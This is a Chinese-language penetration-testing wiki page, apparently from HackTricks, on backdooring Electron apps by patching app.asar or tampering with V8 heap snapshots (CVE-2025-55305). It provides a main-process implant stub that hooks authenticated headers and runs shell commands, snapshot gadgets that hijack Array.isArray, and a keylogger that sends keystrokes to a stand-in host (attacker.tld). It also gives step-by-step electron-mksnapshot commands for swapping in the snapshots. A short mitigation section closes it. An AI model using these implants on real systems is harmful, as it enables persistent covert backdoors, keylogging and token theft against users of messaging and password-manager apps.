# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Electron 本地代码注入与快照篡改

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron 本地代码注入

如果你能够修改或插桩本地安装的 Electron 应用，就可能使其执行任意 JavaScript。参见：


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

有关本地 Node 检查器或 Chromium DevTools 调试接口的利用，请参见 [Node 检查器/CEF 调试滥用](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md)。

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>后渗透：ASAR/主进程植入

如果你获得了 Electron 应用资源目录的**写入权限**，一种非常实用的后渗透手段是**修补 `app.asar`**（或它加载的 JS 入口文件），然后等待用户重新启动应用。与仅影响渲染进程的 XSS 不同，从**主进程**加载的代码会在应用的 **Node.js 运行时**中执行，因此通常可以访问**文件系统**、生成命令进程、钩取 Electron API， 并检查已通过身份验证的应用状态。<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

典型工作流程：

1. 提取 `app.asar`，并根据 `package.json`（`main`）或现有启动逻辑找出真正的引导文件。
2. 在**主进程**中添加一个小型加载器（或添加预加载/主进程钩子），然后重新打包归档文件。
3. 等待应用再次启动，并在用户解锁桌面应用或通过身份验证后，利用植入程序捕获运行时数据。

最简引导补丁示例：

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

实际影响：

- **窃取受信任客户端中的数据**：桌面应用为用户解密或加载数据后，植入程序便可从运行时读取这些数据。因此，**端到端加密消息客户端**（Signal/Slack/Mattermost）和**保险库/机密管理器**在终端层面仍是有价值的攻击目标。
- **滥用会话/令牌**：Electron 植入程序可以窃取应用 Cookie、持有者令牌、请求标头、工作区文件，或运行中的客户端可访问的仓库凭据（例如，经过身份验证的 VS Code 扩展或 Git 集成中的凭据）。
- **借助受害者环境转移攻击**：被修补的应用可以通过受害者的工作站代理请求，复用受害者的 IP、TLS 指纹和应用会话，而不只是外传原始令牌。

> [!NOTE]
> 如果目标启用了**ASAR 完整性** / **OnlyLoadAppFromAsar**，或启用了 Electron 加固**保险丝**，你可能需要改用其他本地代码加载手段（例如滥用保险丝或篡改快照）。有关更多本地植入选项及保险丝详情，请参阅 macOS 专属注入页面。

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>通过篡改 V8 堆快照在本地植入后门（Electron/Chromium）– CVE-2025-55305

基于 Electron 和 Chromium 的应用会在启动时反序列化预先构建的 V8 堆快照（`v8_context_snapshot.bin`，以及可选的 `browser_v8_context_snapshot.bin`），以初始化每个 V8 隔离环境（主进程、预加载进程、渲染进程）。过去，Electron 的完整性保险丝不会将这些快照视为可执行内容，因此它们既绕过了基于保险丝的完整性强制检查，也绕过了操作系统的代码签名检查。因此，在用户可写的安装目录中替换快照，就能在不修改已签名二进制文件或 ASAR 的情况下，隐蔽、持久地在应用中执行代码。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>要点

- 完整性缺口：`EnableEmbeddedAsarIntegrityValidation` 和 `OnlyLoadAppFromAsar` 会验证 ASAR 中的应用 JavaScript，但不会检查 V8 堆快照（CVE-2025-55305）。Chromium 同样不会对快照执行完整性检查。<sup>[[3]](#references)[[4]](#references)</sup>
- 攻击前提：能够在应用的安装目录中写入本地文件。这在 Electron 应用或 Chromium 浏览器安装在用户可写路径下的系统中很常见（例如，Windows 上的 %AppData%\Local；macOS 上的 /Applications，但存在一些限制）。
- 影响：通过篡改常用内置功能（“gadget”），可在任意隔离区中可靠地执行攻击者的 JavaScript，从而实现持久化并绕过代码签名验证。
- 受影响范围：Electron 应用（即使启用了 fuse）以及从用户可写位置加载快照的 Chromium 内核浏览器。

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>无需构建 Chromium 即可生成恶意快照

- 使用预构建的 `electron-mksnapshot` 软件包将有效载荷 JS 编译为快照，并覆盖应用的 `v8_context_snapshot.bin`。<sup>[[5]](#references)[[6]](#references)</sup>

调用 `Array.isArray` 时抛出异常的最小有效载荷：

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>按隔离区路由有效载荷（在主进程与渲染进程中运行不同代码）

- 主进程检测：主进程隔离区中存在仅 Node.js 提供的全局对象，例如 `process.pid`、`process.binding()` 或 `process.dlopen`。
- 浏览器/渲染进程检测：在文档上下文中运行时，可使用仅浏览器提供的全局对象，例如 `alert`。

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>一次性探测主进程 Node.js 功能的示例 gadget

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>渲染进程/浏览器上下文数据窃取概念验证（例如 Slack）

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>操作流程

1) 编写 `payload.js`，篡改常见内置功能（例如 `Array.isArray`），并可选择按隔离区分支执行。
2) 无需 Chromium 源码即可构建快照；使用主版本号与目标 Electron 主版本号匹配的 `electron-mksnapshot`：<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) 根据 fuse 设置覆盖目标应用的快照文件：<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin`（供非主进程使用；除非启用了单独浏览器快照 fuse，否则主进程也会使用此文件）
   - `browser_v8_context_snapshot.bin`（启用 `LoadBrowserProcessSpecificV8Snapshot` 时由主进程使用）
4) 启动应用；每当使用所选内置功能时，gadget 就会执行。

### <span class="translation-source-anchor" id="notes-and-considerations"></span>注意事项与考量

- 绕过完整性检查/签名验证：代码签名检查不会将快照文件视为本机可执行文件；而且从历史上看，Electron 的 fuse 和 Chromium 完整性控制也未涵盖这些文件。
- 持久化：替换用户可写安装目录中的快照，通常会在应用重启后继续生效，而且看起来像是经过签名的合法应用。
- Chromium 浏览器：同样的篡改方式也适用于安装在用户可写位置的 Chrome 及其衍生浏览器。Chrome 采用了其他完整性缓解措施，但明确将物理本地攻击排除在其威胁模型之外。<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>检测与缓解措施

- 将快照视为可执行内容，并将其纳入完整性强制措施（CVE-2025-55305 修复）。
- 优先选择仅管理员可写的安装位置；对 `v8_context_snapshot.bin` 和 `browser_v8_context_snapshot.bin` 建立基线并监控其哈希值。
- 检测早期运行时内置函数被篡改及快照发生意外变化的情况；当反序列化后的快照与预期值不符时发出警报。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [JS-Tap v3：利用 JavaScript 植入程序进行端点后渗透](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [绕过代码完整性检查，在本地对 Signal、1Password、Slack 等应用植入后门](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Electron 熔断开关](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Electron ASAR 完整性](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [V8 自定义启动快照](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium：禁用未签名代码加载（CIG）](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Chrome 安全常见问题：不涵盖物理本地攻击](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
